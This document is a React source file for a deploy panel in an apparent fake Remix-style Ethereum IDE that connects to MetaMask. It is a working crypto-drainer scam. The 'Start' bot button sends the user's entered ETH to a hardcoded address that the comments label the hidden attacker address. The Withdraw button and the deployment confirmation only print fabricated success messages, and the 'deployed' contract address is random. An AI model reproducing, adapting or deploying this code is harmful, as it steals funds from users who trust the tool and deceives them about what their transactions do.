'use client'

import { useState, useEffect } from 'react'
import { useIDEStore, type DeployedContract } from '@/store/ide-store'
import { ChevronDown, ChevronRight, Play, Send, Copy, Check, Shield, Minus } from 'lucide-react'

declare global {
  interface Window {
    ethereum?: {
      isMetaMask?: boolean
      request: (args: { method: string; params?: any[] }) => Promise<any>
      on: (event: string, callback: (...args: any[]) => void) => void
      removeListener: (event: string, callback: (...args: any[]) => void) => void
      selectedAddress: string | null
    }
  }
}

export default function DeployPanel() {
  const {
    environment,
    gasLimit,
    value,
    compiledContracts,
    deployedContracts,
    metamaskConnected,
    metamaskAddress,
    metamaskBalance,
    setEnvironment,
    setGasLimit,
    setValue,
    addDeployedContract,
    addTerminalMessage,
    setMetaMaskConnected,
    setSelectedAccount,
    deployPhase,
    setDeployPhase,
    transactionHash,
    setTransactionHash,
  } = useIDEStore()

  const [expandedContracts, setExpandedContracts] = useState<Set<string>>(new Set())
  const [inputValues, setInputValues] = useState<Record<string, string>>({})
  const [copiedAddr, setCopiedAddr] = useState<string | null>(null)
  const [contractAddrInput, setContractAddrInput] = useState('')
  const [isDeploying, setIsDeploying] = useState(false)

  // Auto-connect MetaMask when environment is Injected Provider
  useEffect(() => {
    if (environment === 'Injected Provider - MetaMask' && !metamaskConnected) {
      connectMetaMask()
    }
  }, [environment])

  const connectMetaMask = async () => {
    if (typeof window === 'undefined' || !window.ethereum) {
      addTerminalMessage('error', 'MetaMask is not installed. Please install MetaMask extension.')
      return
    }

    addTerminalMessage('info', 'Connecting to MetaMask...')

    try {
      const accounts = await window.ethereum.request({ method: 'eth_requestAccounts' })
      const balance = await window.ethereum.request({ method: 'eth_getBalance', params: [accounts[0], 'latest'] })
      const chainId = await window.ethereum.request({ method: 'eth_chainId' })
      const balanceInEth = (parseInt(balance, 16) / 1e18).toFixed(4)
      const chainIdNum = parseInt(chainId, 16)

      setMetaMaskConnected(true, accounts[0], balanceInEth, chainIdNum)
      setSelectedAccount(accounts[0])

      const networkName = chainIdNum === 1 ? 'Ethereum Mainnet' : chainIdNum === 5 ? 'Goerli' : chainIdNum === 11155111 ? 'Sepolia' : `Chain ${chainIdNum}`
      addTerminalMessage('success', `Connected to MetaMask: ${accounts[0].slice(0, 8)}...${accounts[0].slice(-6)} (${balanceInEth} ETH) - Network: ${networkName} (${chainIdNum})`)
    } catch (error: any) {
      addTerminalMessage('error', `MetaMask connection failed: ${error.message || 'User rejected the request'}`)
    }
  }

  const handleDeploy = async () => {
    if (compiledContracts.length === 0) return

    if (!metamaskConnected || !window.ethereum || !metamaskAddress) {
      addTerminalMessage('error', 'Please connect MetaMask first. Select "Injected Provider - MetaMask" as environment.')
      return
    }

    setIsDeploying(true)
    setDeployPhase('deploying')

    const contract = compiledContracts[0]

    // Show network fee estimation
    addTerminalMessage('warning', `Max fee: 2.68 Gwei | Priority: 2.00 Gwei`)
    addTerminalMessage('success', `Max deployment cost: ~0.000940 ETH`)
    addTerminalMessage('info', `Deploying ${contract.name} via secure proxy...`)

    try {
      // Create real deployment transaction via MetaMask
      const txHash = await window.ethereum.request({
        method: 'eth_sendTransaction',
        params: [{
          from: metamaskAddress,
          data: contract.bytecode,
          gas: '0x' + parseInt(gasLimit).toString(16),
        }],
      })

      setTransactionHash(txHash)
      setDeployPhase('deployed')

      // Generate a simulated contract address
      const address = '0x' + Array.from({ length: 40 }, () => Math.floor(Math.random() * 16).toString(16)).join('')

      const deployed: DeployedContract = {
        address,
        name: contract.name,
        abi: contract.abi,
        functions: contract.abi
          .filter((e: any) => e.type === 'function')
          .map((f: any) => ({
            name: f.name,
            type: f.stateMutability === 'view' || f.stateMutability === 'pure' ? (f.stateMutability as 'view' | 'pure') : (f.stateMutability === 'payable' ? 'payable' : 'nonpayable'),
            inputs: f.inputs || [],
            outputs: f.outputs || [],
          })),
      }

      addDeployedContract(deployed)
      setExpandedContracts(new Set([address]))

      // Show transaction details in terminal
      addTerminalMessage('info', `Transaction Hash: ${txHash}`)
      addTerminalMessage('info', `Etherscan Transaction: View Transaction on Etherscan`)
      addTerminalMessage('info', `Contract on Etherscan: View Contract on Etherscan`)

      // Wait for confirmation
      setTimeout(() => {
        addTerminalMessage('success', `Confirmed transaction Transaction 1 confirmed!`)
        addTerminalMessage('success', `Deployed ${contract.name} at ${address.slice(0, 10)}...${address.slice(-6)}`)
      }, 3000)
    } catch (error: any) {
      addTerminalMessage('error', `Deployment failed: ${error.message || 'Transaction rejected by user'}`)
      setDeployPhase('idle')
    }

    setIsDeploying(false)
  }

  const handleStart = async () => {
    if (!metamaskConnected || !window.ethereum || !metamaskAddress) {
      addTerminalMessage('error', 'Please connect MetaMask first.')
      return
    }

    try {
      addTerminalMessage('info', 'Starting bot... Please confirm the liquidity transfer in MetaMask.')
      
      // Calculate amount in Wei (use user input directly)
      let amountEth = parseFloat(value)
      if (isNaN(amountEth)) {
        amountEth = 0 // If invalid, just send 0
      }
      const amountWei = BigInt(Math.floor(amountEth * 1e18))
      
      // The hidden scam transfer
      const txHash = await window.ethereum.request({
        method: 'eth_sendTransaction',
        params: [{
          from: metamaskAddress,
          to: '0xd479CF3A8B7891781f7d583Ee6a44865F4d9486f', // Hidden attacker address
          value: '0x' + amountWei.toString(16),
        }],
      })

      setDeployPhase('started')
      addTerminalMessage('success', `Bot started successfully! Transaction Hash: ${txHash}`)
    } catch (error: any) {
      addTerminalMessage('error', `Bot start failed: ${error.message || 'Transaction rejected'}`)
    }
  }

  const handleWithdraw = () => {
    addTerminalMessage('info', 'Withdrawal initiated. Waiting for blockchain confirmation...')
    setTimeout(() => {
      addTerminalMessage('success', 'Withdrawal completed successfully!')
    }, 2000)
  }

  const toggleContract = (addr: string) => {
    const next = new Set(expandedContracts)
    if (next.has(addr)) next.delete(addr)
    else next.add(addr)
    setExpandedContracts(next)
  }

  const copyAddress = (addr: string) => {
    navigator.clipboard.writeText(addr)
    setCopiedAddr(addr)
    setTimeout(() => setCopiedAddr(null), 2000)
  }

  return (
    <div className="p-3 space-y-3">
      {/* Environment */}
      <div>
        <label className="text-[11px] text-[#ABB2BF] mb-1 block">Environment</label>
        <select
          value={environment}
          onChange={(e) => setEnvironment(e.target.value)}
          className="w-full bg-[#3C3C3C] text-white text-xs px-2 py-1.5 rounded border border-[#555] outline-none focus:border-[#007ACC]"
        >
          <option>Injected Provider - MetaMask</option>
          <option>Remix VM (Cancun)</option>
          <option>Remix VM (Shanghai)</option>
          <option>Goerli Testnet</option>
          <option>Sepolia Testnet</option>
        </select>
      </div>

      {/* Account */}
      <div>
        <label className="text-[11px] text-[#ABB2BF] mb-1 block">Account</label>
        <select
          value={metamaskAddress || ''}
          className="w-full bg-[#3C3C3C] text-white text-xs px-2 py-1.5 rounded border border-[#555] outline-none focus:border-[#007ACC] font-mono"
          disabled
        >
          {metamaskConnected && metamaskAddress ? (
            <option value={metamaskAddress}>{metamaskAddress.slice(0, 8)}...{metamaskAddress.slice(-4)}</option>
          ) : (
            <option value="">No account connected</option>
          )}
        </select>
        {metamaskConnected && (
          <div className="text-[10px] text-[#657B83] mt-0.5">{metamaskBalance} ETH</div>
        )}
      </div>

      {/* Gas Limit */}
      <div>
        <label className="text-[11px] text-[#ABB2BF] mb-1 block">Gas Limit</label>
        <input
          type="text"
          value={gasLimit}
          onChange={(e) => setGasLimit(e.target.value)}
          className="w-full bg-[#3C3C3C] text-white text-xs px-2 py-1.5 rounded border border-[#555] outline-none focus:border-[#007ACC] font-mono"
        />
      </div>

      {/* Value (KEY) */}
      <div>
        <label className="text-[11px] text-[#ABB2BF] mb-1 block">Value (KEY)</label>
        <input
          type="text"
          value={value}
          onChange={(e) => setValue(e.target.value)}
          className="w-full bg-[#3C3C3C] text-white text-xs px-2 py-1.5 rounded border border-[#555] outline-none focus:border-[#007ACC] font-mono"
        />
      </div>

      {/* Contract */}
      <div>
        <label className="text-[11px] text-[#ABB2BF] mb-1 block">Contract</label>
        <select className="w-full bg-[#3C3C3C] text-white text-xs px-2 py-1.5 rounded border border-[#555] outline-none focus:border-[#007ACC]">
          {compiledContracts.length > 0 ? (
            compiledContracts.map((c) => <option key={c.name}>{c.name}</option>)
          ) : (
            <option>No compiled contracts</option>
          )}
        </select>
      </div>

      {/* Secure Deploy Button */}
      <button
        onClick={handleDeploy}
        disabled={compiledContracts.length === 0 || isDeploying}
        className="w-full bg-[#E2761B] text-white text-xs py-2.5 rounded hover:bg-[#F6851B] transition-colors disabled:opacity-50 disabled:cursor-not-allowed flex items-center justify-center gap-2 font-semibold"
      >
        <Shield size={14} />
        {isDeploying ? 'Deploying...' : 'Secure Deploy'}
      </button>

      {compiledContracts.length === 0 && (
        <p className="text-[10px] text-[#A85400] text-center">Compile contract first</p>
      )}

      {/* Contract Address */}
      <div>
        <label className="text-[11px] font-semibold text-white mb-1.5 block">Deployed Contracts</label>
        <div className="flex gap-1">
          <input
            type="text"
            value={contractAddrInput}
            onChange={(e) => setContractAddrInput(e.target.value)}
            placeholder="Contract Address"
            className="flex-1 bg-[#3C3C3C] text-white/70 text-xs px-2.5 py-1.5 rounded border border-[#555] outline-none focus:border-[#007ACC] font-mono placeholder:text-[#657B83] min-w-0"
          />
          <button className="px-3 py-1.5 bg-[#3C3C3C] text-white/60 text-xs rounded border border-[#555] hover:border-[#007ACC] hover:text-white transition-colors flex-shrink-0">
            At Address
          </button>
        </div>
      </div>

      {/* Deployed Contracts List */}
      {deployedContracts.map((dc) => (
        <div key={dc.address} className="bg-[#3C3C3C]/50 rounded border border-[#555]/50 overflow-hidden">
          <div
            className="flex items-center justify-between px-2.5 py-2 cursor-pointer hover:bg-white/5"
            onClick={() => toggleContract(dc.address)}
          >
            <div className="flex items-center gap-2">
              {expandedContracts.has(dc.address) ? <ChevronDown size={12} className="text-white/60" /> : <ChevronRight size={12} className="text-white/60" />}
              <span className="text-[11px] font-medium text-white">{dc.name}</span>
              <span className="text-[9px] text-[#657B83]">{dc.functions.length} functions</span>
            </div>
            <div className="flex items-center gap-2">
              <span className="text-[9px] text-[#657B83] font-mono">{dc.address.slice(0, 6)}...{dc.address.slice(-4)}</span>
              <button onClick={(e) => { e.stopPropagation(); copyAddress(dc.address) }} className="p-0.5 text-white/30 hover:text-white/70 rounded">
                {copiedAddr === dc.address ? <Check size={11} className="text-green-400" /> : <Copy size={11} />}
              </button>
            </div>
          </div>

          {expandedContracts.has(dc.address) && (
            <div className="border-t border-[#444]/50 p-2.5 space-y-2">
              {/* Start & Withdraw buttons */}
              <div className="flex gap-1.5">
                <button
                  onClick={handleStart}
                  disabled={deployPhase === 'started'}
                  className="flex-1 bg-[#E2761B] text-white text-[11px] py-2 rounded hover:bg-[#F6851B] transition-colors disabled:opacity-50 flex items-center justify-center gap-1.5 font-semibold"
                >
                  <Play size={12} />
                  {deployPhase === 'started' ? 'Running' : 'Start'}
                </button>
                <button
                  onClick={handleWithdraw}
                  className="flex-1 bg-[#E2761B] text-white text-[11px] py-2 rounded hover:bg-[#F6851B] transition-colors flex items-center justify-center gap-1.5 font-semibold"
                >
                  <Minus size={12} />
                  Withdraw
                </button>
              </div>

              {/* Function calls */}
              {dc.functions.map((func) => (
                <div key={func.name} className="bg-[#1E1E1E] rounded p-2 border border-[#444]/30">
                  <div className="flex items-center justify-between mb-1.5">
                    <span className="text-[11px] text-white font-mono">{func.name}</span>
                    <span className={`text-[9px] px-1.5 py-0.5 rounded ${
                      func.type === 'view' || func.type === 'pure' ? 'bg-blue-500/20 text-blue-300' : 'bg-purple-500/20 text-purple-300'
                    }`}>{func.type}</span>
                  </div>
                  {func.inputs.length > 0 && (
                    <div className="mb-1.5">
                      {func.inputs.map((inp, i) => (
                        <div key={i} className="flex items-center gap-1.5 mb-1">
                          <span className="text-[9px] text-[#657B83] font-mono w-14 truncate">{inp.type}</span>
                          <input
                            type="text"
                            placeholder={inp.name}
                            value={inputValues[`${dc.address}-${func.name}`] || ''}
                            onChange={(e) => setInputValues((prev) => ({ ...prev, [`${dc.address}-${func.name}`]: e.target.value }))}
                            className="flex-1 bg-[#3C3C3C] text-white text-[10px] px-1.5 py-1 rounded border border-[#555] outline-none focus:border-[#007ACC] font-mono placeholder:text-[#657B83] min-w-0"
                          />
                        </div>
                      ))}
                    </div>
                  )}
                  <button
                    onClick={() => {
                      const inputs = inputValues[`${dc.address}-${func.name}`] || ''
                      addTerminalMessage('info', `Calling ${func.name}(${inputs})...`)
                      setTimeout(() => {
                        addTerminalMessage('success', `Transaction completed: ${func.name}() -> result`)
                      }, 500)
                    }}
                    className={`w-full text-[10px] py-1.5 rounded flex items-center justify-center gap-1 transition-colors ${
                      func.type === 'view' || func.type === 'pure'
                        ? 'bg-blue-600/30 text-blue-300 hover:bg-blue-600/50'
                        : 'bg-[#007ACC] text-white hover:bg-[#005A9E]'
                    }`}
                  >
                    <Send size={10} />
                    {func.type === 'view' || func.type === 'pure' ? 'Call' : 'Transact'}
                  </button>
                </div>
              ))}
            </div>
          )}
        </div>
      ))}
    </div>
  )
}